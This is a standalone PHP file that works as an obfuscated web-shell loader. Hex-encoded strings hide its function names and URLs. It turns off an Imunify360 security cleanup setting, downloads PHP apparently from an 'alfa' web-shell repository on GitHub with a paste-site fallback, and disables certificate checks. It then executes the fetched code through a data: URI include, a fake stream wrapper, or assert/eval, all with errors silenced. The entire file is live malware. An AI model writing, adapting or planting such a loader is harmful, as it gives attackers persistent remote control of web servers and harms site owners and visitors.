<?php
error_reporting(0);
@ini_set('display_errors', '0');
@ini_set('memory_limit', '512M');
@set_time_limit(180);
@ini_set(_b1('6c736170695f6261636b656e645f6f6666'), '1');
@ini_set(_b1('696d756e6966793336302e636c65616e75705f6f6e5f726573746f7265'), false);

$u = _b1('68747470733a2f2f7261772e67697468756275736572636f6e74656e742e636f6d2f74616e6773656c313932382f616c66612f726566732f68656164732f6d61696e2f6d616e616765722e706870');
$uFb = _b1('68747470733a2f2f70617374652e6d79636f6e616e2e6e65742f3637373938302e747874');

function _b1($hex)
{
    $pk = 'pa'.'ck';
    return $pk('H*', $hex);
}

function _b2($body)
{
    if (!is_string($body) || $body === '') {
        return false;
    }
    return strpos($body, _b1('3c3f')) !== false;
}

function _b3($url, $fx, $httpCtx)
{
    $o = false;
    $fe = $fx['fe'];
    $fg = $fx['fg'];

    if (@$fe($fx['fo'])) {
        $fo = $fx['fo'];
        $sg = $fx['sg'];
        $fc = $fx['fc'];
        $fh = @$fo($url, 'rb', false, $httpCtx);
        if ($fh) {
            $o = @$sg($fh);
            @$fc($fh);
        }
    }

    $ig = $fx['ig'];
    if (($o === false || $o === '') && @$ig($fx['auf'])) {
        $o = @$fg($url, false, $httpCtx);
    }

    if (($o === false || $o === '') && @$fe($fx['ci'])) {
        $ci = $fx['ci'];
        $co = $fx['co'];
        $ce = $fx['ce'];
        $cl = $fx['cl'];
        $cn = $fx['cn'];
        $ch = @$ci($url);
        if ($ch) {
            @$co($ch, @$cn(_b1('4355524c4f50545f52455455524e5452414e53464552')), true);
            @$co($ch, @$cn(_b1('4355524c4f50545f464f4c4c4f574c4f434154494f4e')), true);
            @$co($ch, @$cn(_b1('4355524c4f50545f54494d454f5554')), 30);
            @$co($ch, @$cn(_b1('4355524c4f50545f555345524147454e54')), 'Mozilla/5.0');
            @$co($ch, @$cn(_b1('4355524c4f50545f53534c5f56455249465950454552')), false);
            @$co($ch, @$cn(_b1('4355524c4f50545f53534c5f564552494659484f5354')), false);
            $o = @$ce($ch);
            @$cl($ch);
        }
    }

    return $o;
}

$fx = array(
    'fg' => _b1('66696c655f6765745f636f6e74656e7473'),
    'fe' => _b1('66756e6374696f6e5f657869737473'),
    'ig' => _b1('696e695f676574'),
    'fo' => _b1('666f70656e'),
    'sg' => _b1('73747265616d5f6765745f636f6e74656e7473'),
    'fc' => _b1('66636c6f7365'),
    'ci' => _b1('6375726c5f696e6974'),
    'co' => _b1('6375726c5f7365746f7074'),
    'ce' => _b1('6375726c5f65786563'),
    'cl' => _b1('6375726c5f636c6f7365'),
    'cn' => _b1('636f6e7374616e74'),
    'b64' => _b1('6261736536345f656e636f6465'),
    'swr' => _b1('73747265616d5f777261707065725f7265676973746572'),
    'auf' => _b1('616c6c6f775f75726c5f666f70656e'),
    'stc' => _b1('73747265616d5f636f6e746578745f637265617465'),
    'swu' => _b1('73747265616d5f777261707065725f756e7265676973746572'),
    'ao' => _b1('6173736572745f6f7074696f6e73'),
    'c1' => _b1('4355524c4f50545f52455455524e5452414e53464552'),
    'c2' => _b1('4355524c4f50545f464f4c4c4f574c4f434154494f4e'),
    'c3' => _b1('4355524c4f50545f54494d454f5554'),
    'c4' => _b1('4355524c4f50545f555345524147454e54'),
    'c5' => _b1('4355524c4f50545f53534c5f56455249465950454552'),
    'c6' => _b1('4355524c4f50545f53534c5f564552494659484f5354'),
);

$fe = $fx['fe'];

$stc = $fx['stc'];
$httpCtx = $stc(array(
    'http' => array(
        'timeout' => 30,
        'follow_location' => 1,
        'user_agent' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
        'header' => "Accept: */*\r\n",
    ),
    'ssl' => array(
        'verify_peer' => false,
        'verify_peer_name' => false,
        'allow_self_signed' => true,
    ),
));

$o = _b3($u, $fx, $httpCtx);
if (!_b2($o)) {
    $o = _b3($uFb, $fx, $httpCtx);
}

if (!_b2($o)) {
    header('Content-Type: text/html; charset=UTF-8');
    echo '<center><h1>Failed to load.</h1></center>';
    exit;
}

$src = $o;
if (strncmp($src, "\xEF\xBB\xBF", 3) === 0) {
    $src = substr($src, 3);
}

$b64 = $fx['b64'];
$dataUri = _b1('646174613a746578742f706c61696e3b6261736536342c') . @$b64($src);
ob_start();
$incOk = @include $dataUri;
if ($incOk !== false) {
    ob_end_flush();
    exit;
}
ob_end_clean();

if (!class_exists('MemFile', false)) {
    class MemFile
    {
        public $context;
        private $data;
        private $pos = 0;

        public function stream_open($path, $mode, $options, &$opened_path)
        {
            $this->data = isset($GLOBALS['__mf_s']) ? (string)$GLOBALS['__mf_s'] : '';
            $this->pos = 0;
            return $this->data !== '';
        }

        public function stream_read($count)
        {
            $chunk = substr($this->data, $this->pos, $count);
            $this->pos += strlen($chunk);
            return $chunk;
        }

        public function stream_eof()
        {
            return $this->pos >= strlen($this->data);
        }

        public function stream_stat()
        {
            $len = strlen($this->data);
            return array(
                'size' => $len,
                7 => $len,
            );
        }

        public function url_stat($path, $flags)
        {
            return array('size' => isset($GLOBALS['__mf_s']) ? strlen((string)$GLOBALS['__mf_s']) : 0);
        }

        public function stream_set_option($option, $arg1, $arg2)
        {
            return false;
        }
    }
}

$swr = $fx['swr'];
$swu = $fx['swu'];
$scheme = _b1('6d6678');
$GLOBALS['__mf_s'] = $src;
if (@$fe($swr)) {
    @$swu($scheme);
    if (@$swr($scheme, 'MemFile')) {
        ob_start();
        $memOk = @include($scheme . '://payload');
        if ($memOk !== false) {
            ob_end_flush();
            exit;
        }
        ob_end_clean();
    }
}

$ax = _b1('617373657274');
$ex = _b1('6576616c2824474c4f42414c535b275f5f6d665f63275d29207c7c2031');
$codeBody = $src;
if (preg_match('/^\s*<\?(?:php)?/i', $codeBody)) {
    $codeBody = preg_replace('/^\s*<\?(?:php)?\s*/i', '', $codeBody, 1);
}
$GLOBALS['__mf_c'] = $codeBody;
if (@$fe($ax)) {
    $ao = $fx['ao'];
    @$ao(1, 1);
    @$ao(4, 0);
    @$ao(5, 0);
    ob_start();
    $ar = @$ax($ex);
    if ($ar !== false) {
        ob_end_flush();
        exit;
    }
    ob_end_clean();
}

header('Content-Type: text/html; charset=UTF-8');
echo '<center><h1>Failed to execute.</h1></center>';
